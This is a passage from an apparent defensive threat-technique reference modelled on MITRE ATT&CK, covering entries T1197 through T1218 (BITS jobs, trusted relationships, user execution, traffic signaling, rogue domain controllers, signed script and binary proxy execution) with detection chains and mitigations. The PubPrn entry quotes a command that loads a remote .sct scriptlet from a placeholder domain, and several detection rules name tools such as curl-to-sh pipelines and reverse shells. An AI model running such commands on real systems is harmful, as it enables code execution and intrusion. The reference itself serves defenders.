Detect: Behavioral chain: (1) An actor creates or modifies a BITS job via bitsadmin.exe, PowerShell BITS cmdlets, or COM; (2) the job performs HTTP(S)/SMB network transfers while the owning user is logged on; (3) upon job completion/error, BITS launches a notify command (SetNotifyCmdLine) from svchost.exe -k netsvcs -s BITS, often establishing persistence by keeping long-lived jobs.
Prevent:
- User Account Management: Consider limiting access to the BITS interface to specific users or groups.
- Filter Network Traffic: Modify network and/or host firewall rules, as well as other network controls, to only allow legitimate BITS traffic.
- Operating System Configuration: Consider reducing the default BITS job lifetime in Group Policy or by editing the JobInactivityTimeout and MaxDownloadTime Registry values in HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows\BITS.
Read more: https://attack.mitre.org/techniques/T1197

## T1199: Trusted Relationship
names: t1199; trusted relationship
Tactic: initial access
Adversaries may breach or otherwise leverage organizations who have access to intended victims. Access through trusted third party relationship abuses an existing connection that may not be protected or receives less scrutiny than standard mechanisms of gaining access to a network.
Detect: Behavioral chain: (1) sshd or federated SSO logins from third-party networks or identities; (2) rapid sudo/su privilege elevation; (3) access to sensitive paths or east-west SSH.
Prevent:
- Multi-factor Authentication: Require MFA for all delegated administrator accounts.
- User Account Management: Properly manage accounts and permissions used by parties in trusted relationships to minimize potential abuse by the party and if the party is compromised by an adversary.
- Network Segmentation: Network segmentation can be used to isolate infrastructure components that do not require broad network access.
Read more: https://attack.mitre.org/techniques/T1199

## T1200: Hardware Additions
names: t1200; hardware additions
Tactic: initial access
Adversaries may physically introduce computer accessories, networking hardware, or other computing devices into a system or network that can be used as a vector to gain access. Rather than just connecting and distributing payloads via removable storage (i.e. Replication Through Removable Media), more robust hardware additions can be used to introduce new functionalities and/or features into a system that can then be abused.
While public references of usage by threat actors are scarce, many red teams/penetration testers leverage hardware additions for initial access. Commercial and open source products can be leveraged with capabilities such as passive network tapping, network traffic modification (i.e. Adversary-in-the-Middle), keystroke injection, kernel memory reading via DMA, addition of new wireless access points to an existing network, and others.
Detect: Chain: (1) udev / kernel logs show hot-plug (USB/Thunderbolt/PCIe); (2) block device created by udisks/diskarbitration; (3) optional: new network interface or DHCP lease observed.
Prevent:
- Limit Access to Resource Over Network: Establish network access control policies, such as using device certificates and the 802.1x standard.
- Limit Hardware Installation: Block unknown devices and accessories by endpoint security configuration and monitoring agent.
Read more: https://attack.mitre.org/techniques/T1200

## T1201: Password Policy Discovery
names: t1201; password policy discovery
Tactic: discovery
Adversaries may attempt to access detailed information about the password policy used within an enterprise network or cloud environment. Password policies are a way to enforce complex passwords that are difficult to guess or crack through Brute Force. This information may help the adversary to create a list of common passwords and launch dictionary and/or brute force attacks which adhere to the policy (e.g. if the minimum password length should be 8, then not trying passwords such as 'pass123'; not checking for more than 3-4 passwords per account if the lockout is set to 6 as to not lock out accounts).
Detect: Chain: (1) interactive/non-interactive chage -l, grep/cat of PAM config (e.g., /etc/pam.d/common-password, /etc/security/pwquality.conf); (2) optional reads of /etc/login.defs; (3) same user performs account enumeration or password change attempts shortly after.
Prevent:
- Password Policies: Ensure only valid password filters are registered.
Read more: https://attack.mitre.org/techniques/T1201

## T1202: Indirect Command Execution
names: t1202; indirect command execution
Tactic: stealth
Adversaries may abuse utilities that allow for command execution to bypass security restrictions that limit the use of command-line interpreters. Various Windows utilities may be used to execute commands, possibly without invoking cmd. For example, Forfiles, the Program Compatibility Assistant (pcalua.exe), components of the Windows Subsystem for Linux (WSL), Scriptrunner.exe, as well as other utilities may invoke the execution of programs and commands from a Command and Scripting Interpreter, Run window, or via scripts. Adversaries may also abuse the ssh.exe binary to execute malicious commands via the ProxyCommand and LocalCommand options, which can be invoked via the -o flag or by modifying the SSH config file.
Detect: Cause→effect chain: (1) A user or service launches an indirection utility (e.g., forfiles.exe, pcalua.exe, wsl.exe, scriptrunner.exe, ssh.exe with -o ProxyCommand/LocalCommand). (2) That utility spawns a secondary program/command (PowerShell, cmd, msiexec, regsvr32, curl, arbitrary EXE) and/or opens outbound network connections. (3) Optional precursor modification of SSH config to persist LocalCommand/ProxyCommand.
Read more: https://attack.mitre.org/techniques/T1202

## T1203: Exploitation for Client Execution
names: t1203; exploitation for client execution
Tactic: execution
Adversaries may exploit software vulnerabilities in client applications to execute code. Vulnerabilities can exist in software due to unsecure coding practices that can lead to unanticipated behavior. Adversaries can take advantage of certain vulnerabilities through targeted exploitation for the purpose of arbitrary code execution. Oftentimes the most valuable exploits to an offensive toolkit are those that can be used to obtain code execution on a remote system because they can be used to gain access to that system. Users will expect to see files related to the applications they commonly used to do work, so they are a useful target for exploit research and development because of their high utility.
Several types exist:
### Browser-based Exploitation
Detect: Cause→effect chain: (1) Browser/Office/reader process logs crash/segfault or abnormal sandbox message, (2) new executable/script/write occurs in $HOME (Downloads, ~/.cache, /tmp), (3) unexpected child like curl/wget/bash/python opens network connections soon after.
Prevent:
- Exploit Protection: Security applications that look for behavior used during exploitation such as Windows Defender Exploit Guard (WDEG) and the Enhanced Mitigation Experience Toolkit (EMET) can be used to mitigate some exploitation behavior.
- Update Software: Perform regular software updates to mitigate exploitation risk.
- Application Isolation and Sandboxing: Browser sandboxes can be used to mitigate some of the impact of exploitation, but sandbox escapes may still exist.
Read more: https://attack.mitre.org/techniques/T1203

## T1204: User Execution
names: t1204; user execution
Tactic: execution
An adversary may rely upon specific actions by a user in order to gain execution. Users may be subjected to social engineering to get them to execute malicious code by, for example, opening a malicious document file or link. These user actions will typically be observed as follow-on behavior from forms of Phishing.
While User Execution frequently occurs shortly after Initial Access it may occur at other phases of an intrusion, such as when an adversary places a file in a shared directory or on a user's desktop hoping that a user will click on it. This activity may also be seen shortly after Internal Spearphishing.
Adversaries may also deceive users into performing actions such as:
* Enabling Remote Access Tools, allowing direct control of the system to the adversary
* Running malicious JavaScript in their browser, allowing adversaries to Steal Web Session Cookies
Detect: Cause→effect chain: (1) User app/browser/archiver logs an open/click or abnormal exit, (2) new executable/script/archive extracted into $HOME/Downloads, /tmp, or ~/.cache, (3) parent app spawns shell/interpreter (bash/sh/python/node/curl/wget) or desktop file, and (4) new outbound connection(s) from the child lineage.
Prevent:
- User Training: Use user training as a way to bring awareness to common phishing and spearphishing techniques and how to raise suspicion for potentially malicious events.
- Execution Prevention: Application control may be able to prevent the running of executables masquerading as other files.
- Behavior Prevention on Endpoint: On Windows 10, enable Attack Surface Reduction (ASR) rules to prevent executable files from running unless they meet a prevalence, age, or trusted list criteria and to prevent Office applications from creating potentially malicious executable content by blocking malicious code from being written to disk.
- Restrict Web-Based Content: If a link is being visited by a user, block unknown or unused files in transit by default that should not be downloaded or by policy from suspicious sites as a best practice to prevent some vectors, such as .scr, .exe, .pif, .cpl, etc.
Read more: https://attack.mitre.org/techniques/T1204

## T1204.001: User Execution: Malicious Link
names: t1204.001; malicious link
Tactic: execution
An adversary may rely upon a user clicking a malicious link in order to gain execution. Users may be subjected to social engineering to get them to click on a link that will lead to code execution. This user action will typically be observed as follow-on behavior from Spearphishing Link. Clicking on a link may also lead to other execution techniques such as exploitation of a browser or application vulnerability via Exploitation for Client Execution. Links may also lead users to download files that require execution via Malicious File.
Detect: Behavioral chain: (1) browser/office/GUI mail client opens a URL, (2) outbound connection to untrusted domain, (3) a new file is saved in $HOME/Downloads, /tmp, or cache immediately after.
Prevent:
- Network Intrusion Prevention: If a link is being visited by a user, network intrusion prevention systems and systems designed to scan and remove malicious downloads can be used to block activity.
- User Training: Use user training as a way to bring awareness to common phishing and spearphishing techniques and how to raise suspicion for potentially malicious events.
- Restrict Web-Based Content: If a link is being visited by a user, block unknown or unused files in transit by default that should not be downloaded or by policy from suspicious sites as a best practice to prevent some vectors, such as .scr, .exe, .pif, .cpl, etc.
Read more: https://attack.mitre.org/techniques/T1204/001

## T1204.002: User Execution: Malicious File
names: t1204.002; malicious file
Tactic: execution
An adversary may rely upon a user opening a malicious file in order to gain execution. Users may be subjected to social engineering to get them to open a file that will lead to code execution. This user action will typically be observed as follow-on behavior from Spearphishing Attachment. Adversaries may use several types of files that require a user to execute them, including .doc, .pdf, .xls, .rtf, .scr, .exe, .lnk, .pif, .cpl, .reg, and .iso.
Adversaries may employ various forms of Masquerading and Obfuscated Files or Information to increase the likelihood that a user will open and successfully execute a malicious file. These methods may include using a familiar naming convention and/or password protecting the file and supplying instructions to a user on how to open it.
Detect: User or desktop application writes a new file to ~/Downloads, /tmp, or mounted removable media followed by execve of a risky interpreter/loader (bash, sh, python, perl, php, node, curl|wget piping to sh, ld.so, rdesktop, xdg-open - with unusual args).
Prevent:
- Execution Prevention: Application control may be able to prevent the running of executables masquerading as other files.
- Behavior Prevention on Endpoint: On Windows 10, various Attack Surface Reduction (ASR) rules can be enabled to prevent the execution of potentially malicious executable files (such as those that have been downloaded and executed by Office applications/scripting interpreters/email clients or that do not meet specific prevalence, age, or trusted list criteria).
- User Training: Use user training as a way to bring awareness to common phishing and spearphishing techniques and how to raise suspicion for potentially malicious events.
Read more: https://attack.mitre.org/techniques/T1204/002

## T1204.003: User Execution: Malicious Image
names: t1204.003; malicious image
Tactic: execution
Adversaries may rely on a user running a malicious image to facilitate execution. Amazon Web Services (AWS) Amazon Machine Images (AMIs), Google Cloud Platform (GCP) Images, and Azure Images as well as popular container runtimes such as Docker can be backdoored. Backdoored images may be uploaded to a public repository via Upload Malware, and users may then download and deploy an instance or container from the image without realizing the image is malicious, thus bypassing techniques that specifically achieve Initial Access. This can lead to the execution of malicious code, such as code that executes cryptocurrency mining, in the instance or container.
Adversaries may also name images a certain way to increase the chance of users mistakenly deploying an instance or container from the image (ex: Match Legitimate Resource Name or Location).
Detect: CONTAINERS (Docker/K8s/containerd): A user pulls an untrusted image from a public/unknown registry and then creates/starts a container from that image.
Prevent:
- Code Signing: Utilize a trust model such as Docker Content Trust with digital signatures to ensure runtime verification of the integrity and publisher of specific image tags.
- Network Intrusion Prevention: Network prevention intrusion systems and systems designed to scan and remove malicious downloads can be used to block activity.
- User Training: Train users to be aware of the existence of malicious images and how to avoid deploying instances and containers from them.
- Audit: Audit images deployed within the environment to ensure they do not contain any malicious components.
Read more: https://attack.mitre.org/techniques/T1204/003

## T1204.004: User Execution: Malicious Copy and Paste
names: t1204.004; malicious copy and paste
Tactic: execution
An adversary may rely upon a user copying and pasting code in order to gain execution. Users may be subjected to social engineering to get them to copy and paste code directly into a Command and Scripting Interpreter. One such strategy is "ClickFix," in which adversaries present users with seemingly helpful solutions—such as prompts to fix errors or complete CAPTCHAs—that instead instruct the user to copy and paste malicious code.
Malicious websites, such as those used in Drive-by Compromise, may present fake error messages or CAPTCHA prompts that instruct users to open a terminal or the Windows Run Dialog box and execute an arbitrary command. These commands may be obfuscated using encoding or other techniques to conceal malicious intent. Once executed, the adversary will typically be able to establish a foothold on the victim's machine.
Detect: User pastes a multi-line or one-liner into a terminal (bash/zsh) that downloads/decodes and executes content.
Prevent:
- Execution Prevention: Use application control where appropriate.
- Network Intrusion Prevention: If a link is being requested by a user, network intrusion prevention systems and systems designed to scan and remove malicious downloads can be used to block activity.
- Restrict Web-Based Content: If a link is being requested by a user, block unknown or unused files in transit by default that should not be downloaded or by policy from suspicious sites as a best practice to prevent some vectors, such as .scr, .exe, .pif, .cpl, etc.
Read more: https://attack.mitre.org/techniques/T1204/004

## T1204.005: User Execution: Malicious Library
names: t1204.005; malicious library
Tactic: execution
Adversaries may rely on a user installing a malicious library to facilitate execution. Threat actors may Upload Malware to package managers such as NPM and PyPi, as well as to public code repositories such as GitHub. Users may install libraries without realizing they are malicious, thus bypassing techniques that specifically achieve Initial Access. This can lead to the execution of malicious code, such as code that establishes persistence, steals data, or mines cryptocurrency.
In some cases, threat actors may compromise and backdoor existing popular libraries (i.e., Compromise Software Dependencies and Development Tools). Alternatively, they may create entirely new packages and leverage behaviors such as typosquatting to encourage users to install them.
Detect: User-initiated installation of Python (pip), NodeJS (npm), or other language libraries, followed by unexpected network connections, credential access, or startup file modifications.
Prevent:
- Limit Software Installation: Where possible, consider requiring developers to pull from internal repositories containing verified and approved packages rather than from external ones.
- Network Intrusion Prevention: Network prevention intrusion systems and systems designed to scan and remove malicious downloads can be used to block activity.
- User Training: Train developers to be aware of the existence of malicious libraries and how to avoid installing them.
Read more: https://attack.mitre.org/techniques/T1204/005

## T1205: Traffic Signaling
names: t1205; traffic signaling
Tactic: stealth, persistence, command and control
Adversaries may use traffic signaling to hide open ports or other malicious functionality used for persistence or command and control. Traffic signaling involves the use of a magic value or sequence that must be sent to a system to trigger a special response, such as opening a closed port or executing a malicious task. This may take the form of sending a series of packets with certain characteristics before a port will be opened that the adversary can use for command and control. Usually this series of packets consists of attempted connections to a predefined sequence of closed ports (i.e. Port Knocking), but can involve unusual flags, specific strings, or other unique characteristics. After the sequence is completed, opening a port may be accomplished by the host-based firewall, but could also be implemented by custom software.
Detect: Closed-port knock sequence from a remote IP followed by on-host firewall change (iptables/nftables) or daemon starts listening (socket open) and a successful TCP/UDP connect.
Prevent:
- Filter Network Traffic: Mitigation of some variants of this technique could be achieved through the use of stateful firewalls, depending upon how it is implemented.
- Disable or Remove Feature or Program: Disable Wake-on-LAN if it is not needed within an environment.
Read more: https://attack.mitre.org/techniques/T1205

## T1205.001: Traffic Signaling: Port Knocking
names: t1205.001; port knocking
Tactic: stealth, persistence, command and control
Adversaries may use port knocking to hide open ports used for persistence or command and control. To enable a port, an adversary sends a series of attempted connections to a predefined sequence of closed ports. After the sequence is completed, opening a port is often accomplished by the host based firewall, but could also be implemented by custom software.
This technique has been observed both for the dynamic opening of a listening port as well as the initiating of a connection to a listening server on a different system.
The observation of the signal packets to trigger the communication can be conducted through different methods. One means, originally implemented by Cd00r, is to use the libpcap libraries to sniff for the packets in question. Another method leverages raw sockets, which enables the malware to use ports that are already open for use by other programs.
Detect: A source performs a short closed-port sequence; the host then modifies iptables/nftables/ufw rules or starts a daemon binding a new socket, followed by a successful connection from the same source.
Prevent:
- Filter Network Traffic: Mitigation of some variants of this technique could be achieved through the use of stateful firewalls, depending upon how it is implemented.
Read more: https://attack.mitre.org/techniques/T1205/001

## T1205.002: Traffic Signaling: Socket Filters
names: t1205.002; socket filters
Tactic: stealth, persistence, command and control
Adversaries may attach filters to a network socket to monitor then activate backdoors used for persistence or command and control. With elevated permissions, adversaries can use features such as the libpcap library to open sockets and install filters to allow or disallow certain types of data to come through the socket. The filter may apply to all traffic passing through the specified network interface (or every interface if not specified). When the network interface receives a packet matching the filter criteria, additional actions can be triggered on the host, such as activation of a reverse shell.
Detect: Process creates a raw/packet socket and attaches a (e)BPF filter (setsockopt SO_ATTACH_FILTER/ATTACH_BPF or bpf(BPF_PROG_LOAD)).
Prevent:
- Filter Network Traffic: Mitigation of some variants of this technique could be achieved through the use of stateful firewalls, depending upon how it is implemented.
Read more: https://attack.mitre.org/techniques/T1205/002

## T1207: Rogue Domain Controller
names: t1207; rogue domain controller
Tactic: defense impairment
Adversaries may register a rogue Domain Controller to enable manipulation of Active Directory data. DCShadow may be used to create a rogue Domain Controller (DC). DCShadow is a method of manipulating Active Directory (AD) data, including objects and schemas, by registering (or reusing an inactive registration) and simulating the behavior of a DC. Once registered, a rogue DC may be able to inject and replicate changes into AD infrastructure for any domain object, including credentials and keys.
Registering a rogue DC involves creating a new server and nTDSDSA objects in the Configuration partition of the AD schema, which requires Administrator privileges (either Domain or local to the DC) or the KRBTGT hash.
Detect: Detection of rogue Domain Controller registration and Active Directory replication abuse by correlating: (1) creation/modification of nTDSDSA and server objects in the Configuration partition, (2) unexpected usage of Directory Replication Service SPNs (GC/ or E3514235-4B06-11D1-AB04-00C04FC2DCD2), (3) replication RPC calls (DrsAddEntry, DrsReplicaAdd, GetNCChanges) originating from non-DC hosts, and (4) Kerberos authentication by non-DC machines using DRS-related SPNs.
Read more: https://attack.mitre.org/techniques/T1207

## T1210: Exploitation of Remote Services
names: t1210; exploitation of remote services
Tactic: lateral movement
Adversaries may exploit remote services to gain unauthorized access to internal systems once inside of a network. Exploitation of a software vulnerability occurs when an adversary takes advantage of a programming error in a program, service, or within the operating system software or kernel itself to execute adversary-controlled code. A common goal for post-compromise exploitation of remote services is for lateral movement to enable access to a remote system.
Detect: Links inbound network access to SSHD/SMB/NFS/Databases or custom daemons with subsequent daemon crash/restart, core dump, or spawning of shells/reverse shells from the service context, indicating remote exploitation.
Prevent:
- Disable or Remove Feature or Program: Minimize available services to only those that are necessary.
- Vulnerability Scanning: Regularly scan the internal network for available services to identify new and potentially vulnerable services.
- Exploit Protection: Security applications that look for behavior used during exploitation such as Windows Defender Exploit Guard (WDEG) and the Enhanced Mitigation Experience Toolkit (EMET) can be used to mitigate some exploitation behavior.
- Network Segmentation: Segment networks and systems appropriately to reduce access to critical systems and services to controlled methods.
Read more: https://attack.mitre.org/techniques/T1210

## T1211: Exploitation for Stealth
names: t1211; exploitation for stealth
Tactic: stealth
Adversaries may exploit vulnerabilities to evade detection by hiding activity, suppressing logging, or operating within trusted or unmonitored components.
Adversaries may exploit a system or application vulnerability to avoid detection while maintaining access within an environment. Exploitation occurs when an adversary leverages a programming flaw to execute code in a manner that minimizes visibility or blends in with legitimate activity.
Rather than directly disabling defenses, adversaries may use exploitation to circumvent monitoring and logging mechanisms. This can include abusing vulnerabilities in logging pipelines, security tools, or cloud infrastructure to evade audit trails, suppress alerts, or operate without generating telemetry.
Detect: Detects kernel- or user-space exploitation attempts targeting auditd, AV daemons, or security monitoring agents.
Prevent:
- Exploit Protection: Security applications that look for behavior used during exploitation such as Windows Defender Exploit Guard (WDEG) and the Enhanced Mitigation Experience Toolkit (EMET) can be used to mitigate some exploitation behavior.
- Update Software: Update software regularly by employing patch management for internal enterprise endpoints and servers.
- Threat Intelligence Program: Develop a robust cyber threat intelligence capability to determine what types and levels of threat may use software exploits and 0-days against a particular organization.
- Application Isolation and Sandboxing: Make it difficult for adversaries to advance their operation through exploitation of undiscovered or unpatched vulnerabilities by using sandboxing.
Read more: https://attack.mitre.org/techniques/T1211

## T1212: Exploitation for Credential Access
names: t1212; exploitation for credential access
Tactic: credential access
Adversaries may exploit software vulnerabilities in an attempt to collect credentials. Exploitation of a software vulnerability occurs when an adversary takes advantage of a programming error in a program, service, or within the operating system software or kernel itself to execute adversary-controlled code.
Detect: Detects exploitation of authentication daemons or PAM modules.
Prevent:
- Exploit Protection: Security applications that look for behavior used during exploitation such as Windows Defender Exploit Guard (WDEG) and the Enhanced Mitigation Experience Toolkit (EMET) can be used to mitigate some exploitation behavior.
- Update Software: Update software regularly by employing patch management for internal enterprise endpoints and servers.
- Application Developer Guidance: Application developers should consider taking measures to validate authentication requests by enabling one-time passwords, providing timestamps or sequence numbers for messages sent, using digital signatures, and/or using random session keys.
- Threat Intelligence Program: Develop a robust cyber threat intelligence capability to determine what types and levels of threat may use software exploits and 0-days against a particular organization.
Read more: https://attack.mitre.org/techniques/T1212

## T1213: Data from Information Repositories
names: t1213; data from information repositories
Tactic: collection
Adversaries may leverage information repositories to mine valuable information. Information repositories are tools that allow for storage of information, typically to facilitate collaboration or information sharing between users, and can store a wide variety of data that may aid adversaries in further objectives, such as Credential Access, Lateral Movement, or Defense Evasion, or direct access to the target information. Adversaries may also abuse external sharing features to share sensitive documents with recipients outside of the organization (i.e., Transfer Data to Cloud Account).
The following is a brief list of example information that may hold potential value to an adversary and may also be found on an information repository:
* Policies, procedures, and standards
* Physical / logical network diagrams
* System architecture diagrams
* Technical system documentation
Detect: Command-line tools (e.g., curl, rsync, wget, or custom Python scripts) used to scrape documentation systems or internal REST APIs.
Prevent:
- Multi-factor Authentication: Use two or more pieces of evidence to authenticate to a system; such as username and password in addition to a token from a physical smart card or token generator.
- Out-of-Band Communications Channel: Create plans for leveraging a secure out-of-band communications channel, rather than existing in-network chat applications, in case of a security incident.
- User Training: Develop and publish policies that define acceptable information to be stored in repositories.
- Software Configuration: Consider implementing data retention policies to automate periodically archiving and/or deleting data that is no longer needed.
Read more: https://attack.mitre.org/techniques/T1213

## T1213.001: Data from Information Repositories: Confluence
names: t1213.001
Tactic: collection
Adversaries may leverage Confluence repositories to mine valuable information. Often found in development environments alongside Atlassian JIRA, Confluence is generally used to store development-related documentation; however, it may contain more diverse categories of useful information, such as:
* Policies, procedures, and standards
* Physical / logical network diagrams
* System architecture diagrams
* Technical system documentation
* Testing / development credentials (i.e., Unsecured Credentials)
* Work / project schedules
* Source code snippets
* Links to network shares and other internal resources
Detect: Detection of excessive or programmatic access to Confluence spaces or pages, particularly by privileged users, through a combination of access logs, API usage, and identity context.
Prevent:
- User Training: Develop and publish policies that define acceptable information to be stored in Confluence repositories.
- Audit: Consider periodic review of accounts and privileges for critical and sensitive Confluence repositories.
- User Account Management: Enforce the principle of least-privilege.
Read more: https://attack.mitre.org/techniques/T1213/001

## T1213.002: Data from Information Repositories: Sharepoint
names: t1213.002
Tactic: collection
Adversaries may leverage the SharePoint repository as a source to mine valuable information. SharePoint will often contain useful information for an adversary to learn about the structure and functionality of the internal network and systems. For example, the following is a list of example information that may hold potential value to an adversary and may also be found on SharePoint:
* Policies, procedures, and standards
* Physical / logical network diagrams
* System architecture diagrams
* Technical system documentation
* Testing / development credentials (i.e., Unsecured Credentials)
* Work / project schedules
* Source code snippets
* Links to network shares and other internal resources
Detect: Privileged or rarely used accounts performing bulk access to SharePoint files or metadata over a short time window, indicating potential scripted collection of sensitive internal documents.
Prevent:
- Audit: Consider periodic review of accounts and privileges for critical and sensitive SharePoint repositories.
- User Account Management: Enforce the principle of least-privilege.
- User Training: Develop and publish policies that define acceptable information to be stored in SharePoint repositories.
Read more: https://attack.mitre.org/techniques/T1213/002

## T1213.003: Data from Information Repositories: Code Repositories
names: t1213.003; code repositories
Tactic: collection
Adversaries may leverage code repositories to collect valuable information. Code repositories are tools/services that store source code and automate software builds. They may be hosted internally or privately on third party sites such as Github, GitLab, SourceForge, and BitBucket. Users typically interact with code repositories through a web application or command-line utilities such as git.
Once adversaries gain access to a victim network or a private code repository, they may collect sensitive information such as proprietary source code or Unsecured Credentials contained within software's source code. Having access to software's source code may allow adversaries to develop Exploits, while credentials may provide access to additional resources using Valid Accounts.
**Note:** This is distinct from Code Repositories, which focuses on conducting Reconnaissance via public code repositories.
Detect: Anomalous or bulk download activity from private or restricted repositories by non-developer or privileged accounts, often preceded by unusual login behavior (e.g., unfamiliar geo, OAuth token use, elevated API rate).
Prevent:
- User Training: Develop and publish policies that define acceptable information to be stored in code repositories.
- Audit: Consider periodic reviews of accounts and privileges for critical and sensitive code repositories.
- User Account Management: Enforce the principle of least-privilege.
- Multi-factor Authentication: Use multi-factor authentication for logons to code repositories.
Read more: https://attack.mitre.org/techniques/T1213/003

## T1213.004: Data from Information Repositories: Customer Relationship Management Software
names: t1213.004; customer relationship management software
Tactic: collection
Adversaries may leverage Customer Relationship Management (CRM) software to mine valuable information. CRM software is used to assist organizations in tracking and managing customer interactions, as well as storing customer data.
Once adversaries gain access to a victim organization, they may mine CRM software for customer data. This may include personally identifiable information (PII) such as full names, emails, phone numbers, and addresses, as well as additional details such as purchase histories and IT support interactions. By collecting this data, an adversary may be able to send personalized Phishing emails, engage in SIM swapping, or otherwise target the organization’s customers in ways that enable financial gain or the compromise of additional organizations.
Detect: Anomalous high-volume access to customer records in CRM software by a non-CRM admin user account, especially following initial authentication from a rare location or device.
Prevent:
- User Account Management: Enforce the principle of least-privilege.
- User Training: Develop and publish policies that define acceptable information to be stored in CRM databases and acceptable handling of customer data.
- Software Configuration: Consider implementing data retention policies to automate periodically archiving and/or deleting data that is no longer needed.
- Audit: Consider periodic review of accounts and privileges for critical and sensitive CRM data.
Read more: https://attack.mitre.org/techniques/T1213/004

## T1213.005: Data from Information Repositories: Messaging Applications
names: t1213.005; messaging applications
Tactic: collection
Adversaries may leverage chat and messaging applications, such as Microsoft Teams, Google Chat, and Slack, to mine valuable information.
The following is a brief list of example information that may hold potential value to an adversary and may also be found on messaging applications:
* Testing / development credentials (i.e., Chat Messages)
* Source code snippets
* Links to network shares and other internal resources
* Proprietary data
* Discussions about ongoing incident response efforts
In addition to exfiltrating data from messaging applications, adversaries may leverage data from chat messages in order to improve their targeting - for example, by learning more about an environment or evading ongoing incident response efforts.
Detect: Atypical access to Slack or Teams conversations via APIs, automation tokens, or bulk message export functionality, particularly after an account takeover or rare sign-in pattern.
Prevent:
- User Training: Develop and publish policies that define acceptable information to be posted in chat applications.
- Audit: Preemptively search through communication services to find inappropriately shared data, and take actions to reduce exposure when found.
- Out-of-Band Communications Channel: Implement secure out-of-band communication channels to use as an alternative to in-network chat applications during a security incident.
Read more: https://attack.mitre.org/techniques/T1213/005

## T1213.006: Data from Information Repositories: Databases
names: t1213.006
Tactic: collection
Adversaries may leverage databases to mine valuable information. These databases may be hosted on-premises or in the cloud (both in platform-as-a-service and software-as-a-service environments).
Examples of databases from which information may be collected include MySQL, PostgreSQL, MongoDB, Amazon Relational Database Service, Azure SQL Database, Google Firebase, and Snowflake. Databases may include a variety of information of interest to adversaries, such as usernames, hashed passwords, personally identifiable information, and financial data. Data collected from databases may be used for Lateral Movement, Command and Control, or Exfiltration. Data exfiltrated from databases may also be used to extort victims or may be sold for profit.
Detect: Unusual database command-line access (e.g., psql, mysql, mongo) from non-admin users, occurring outside typical automation windows or without known service context.
Prevent:
- User Training: Develop and publish policies that define acceptable information to be stored in databases and acceptable handling of customer data.
- Encrypt Sensitive Information: Encrypt data stored at rest in databases.
- Software Configuration: Consider implementing data retention policies to automate periodically archiving and/or deleting data that is no longer needed.
- User Account Management: Enforce the principle of least-privilege.
Read more: https://attack.mitre.org/techniques/T1213/006

## T1216: System Script Proxy Execution
names: t1216; system script proxy execution
Tactic: stealth
Adversaries may use trusted scripts, often signed with certificates, to proxy the execution of malicious files. Several Microsoft signed scripts that have been downloaded from Microsoft or are default on Windows installations can be used to proxy execution of other files. This behavior may be abused by adversaries to execute malicious files that could bypass application control and signature validation on systems.
Detect: Execution of Microsoft-signed scripts (e.g., pubprn.vbs, installutil.exe, wscript.exe, cscript.exe) used to proxy execution of untrusted or external binaries.
Prevent:
- Execution Prevention: Certain signed scripts that can be used to execute other programs may not be necessary within a given environment.
Read more: https://attack.mitre.org/techniques/T1216

## T1216.001: System Script Proxy Execution: PubPrn
names: t1216.001
Tactic: stealth
Adversaries may use PubPrn to proxy execution of malicious remote files. PubPrn.vbs is a Visual Basic script that publishes a printer to Active Directory Domain Services. The script may be signed by Microsoft and is commonly executed through the Windows Command Shell via Cscript.exe. For example, the following code publishes a printer within the specified domain: cscript pubprn Printer1 LDAP://CN=Container1,DC=Domain1,DC=Com.
Adversaries may abuse PubPrn to execute malicious payloads hosted on remote sites. To do so, adversaries may set the second script: parameter to reference a scriptlet file (.sct) hosted on a remote site. An example command is pubprn.vbs 127.0.0.1 script:https://mydomain.com/folder/file.sct. This behavior may bypass signature validation restrictions and application control solutions that do not account for abuse of this script.
Detect: Execution of PubPrn.vbs via cscript.exe using the 'script:' moniker to load and execute a remote .sct scriptlet file, bypassing signature validation and proxying remote payloads through a signed Microsoft script host.
Prevent:
- Execution Prevention: Certain signed scripts that can be used to execute other programs may not be necessary within a given environment.
- Behavior Prevention on Endpoint: On Windows 10, update Windows Defender Application Control policies to include rules that block the older, vulnerable versions of PubPrn.
Read more: https://attack.mitre.org/techniques/T1216/001

## T1216.002: System Script Proxy Execution: SyncAppvPublishingServer
names: t1216.002
Tactic: stealth
Adversaries may abuse SyncAppvPublishingServer.vbs to proxy execution of malicious PowerShell commands. SyncAppvPublishingServer.vbs is a Visual Basic script associated with how Windows virtualizes applications (Microsoft Application Virtualization, or App-V). For example, Windows may render Win32 applications to users as virtual applications, allowing users to launch and interact with them as if they were installed locally.
The SyncAppvPublishingServer.vbs script is legitimate, may be signed by Microsoft, and is commonly executed from \System32 through the command line via wscript.exe.
Adversaries may abuse SyncAppvPublishingServer.vbs to bypass PowerShell execution restrictions and evade defensive counter measures by "living off the land." Proxying execution may function as a trusted/signed alternative to directly invoking powershell.exe.
Detect: Execution of SyncAppvPublishingServer.vbs through wscript.exe with a command-line containing embedded PowerShell, proxying malicious PowerShell execution through a Microsoft-signed VBScript interpreter to evade detection and restrictions.
Prevent:
- Execution Prevention: Certain signed scripts that can be used to execute other programs may not be necessary within a given environment.
Read more: https://attack.mitre.org/techniques/T1216/002

## T1217: Browser Information Discovery
names: t1217; browser information discovery
Tactic: discovery
Adversaries may enumerate information about browsers to learn more about compromised environments. Data saved by browsers (such as bookmarks, accounts, and browsing history) may reveal a variety of personal information about users (e.g., banking sites, relationships/interests, social media, etc.) as well as details about internal network resources such as servers, tools/dashboards, or other related infrastructure.
Browser information may also highlight additional targets after an adversary has access to valid credentials, especially Credentials In Files associated with logins cached by a browser.
Specific storage locations vary based on platform and/or application, but browser information is typically stored in local files and databases (e.g., %APPDATA%/Google/Chrome).
Detect: Unauthorized shell or script-based access to browser config or SQLite history files, typically in ~/.config/google-chrome/, ~/.mozilla/, or ~/.var/app folders, indicating enumeration of bookmarks or saved credentials.
Read more: https://attack.mitre.org/techniques/T1217

## T1218: System Binary Proxy Execution
names: t1218; system binary proxy execution
Tactic: stealth
Adversaries may bypass process and/or signature-based defenses by proxying execution of malicious content with signed, or otherwise trusted, binaries. Binaries used in this technique are often Microsoft-signed files, indicating that they have been either downloaded from Microsoft or are already native in the operating system. Binaries signed with trusted digital certificates can typically execute on Windows systems protected by digital signature validation. Several Microsoft signed binaries that are default on Windows installations can be used to proxy execution of other files or commands.
Similarly, on Linux systems adversaries may abuse trusted binaries such as split to proxy execution of malicious commands.
Detect: Execution of trusted system binaries (e.g., split, tee, bash, env) used in uncommon sequences or chained behaviors to execute malicious payloads or perform actions inconsistent with normal system or script behavior.
Prevent:
